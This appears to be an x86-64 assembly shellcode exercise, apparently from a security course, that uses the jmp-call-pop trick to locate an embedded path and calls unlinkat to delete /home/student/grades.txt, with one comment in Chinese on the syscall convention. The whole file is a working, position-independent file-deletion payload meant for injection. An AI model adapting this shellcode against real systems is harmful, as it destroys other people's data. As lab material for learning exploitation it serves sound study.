#include <sys/syscall.h>

#define STRING	"/home/student/grades.txt\0"

.globl main
    .type main, @function

main:
    jmp calladdr

popladdr:
    popq    %rsi                /* rsi -> address of the string "grades.txt" */

    /* syscall: unlinkat(AT_FDCWD = -100, pathname = rsi, flags = 0) */
    /*Linux x86_64 原子系统调用约定：rax = syscall number，rdi,rsi,rdx 分别为前三个参数*/
    movq    $263, %rax          /* unlinkat syscall number on x86_64 = 263 */
    movq    $-100, %rdi         /* AT_FDCWD */
    xorq    %rdx, %rdx          /* flags = 0 */
    syscall                     /* perform unlinkat; rax = return */

    /* if rax < 0 => error encoded as -errno; return errno as exit code for debugging.
       else exit 0. */
    testq   %rax, %rax
    jns     unlink_ok

    /* failure: rax is negative (-errno) -> make it positive and exit(errno) */
    negq    %rax
    movq    %rax, %rdi          /* exitcode = errno */
    movq    $60, %rax           /* exit syscall */
    syscall

unlink_ok:
    xorq    %rdi, %rdi          /* exitcode = 0 */
    movq    $60, %rax           /* exit syscall */
    syscall

calladdr:
    call popladdr
    .ascii	STRING 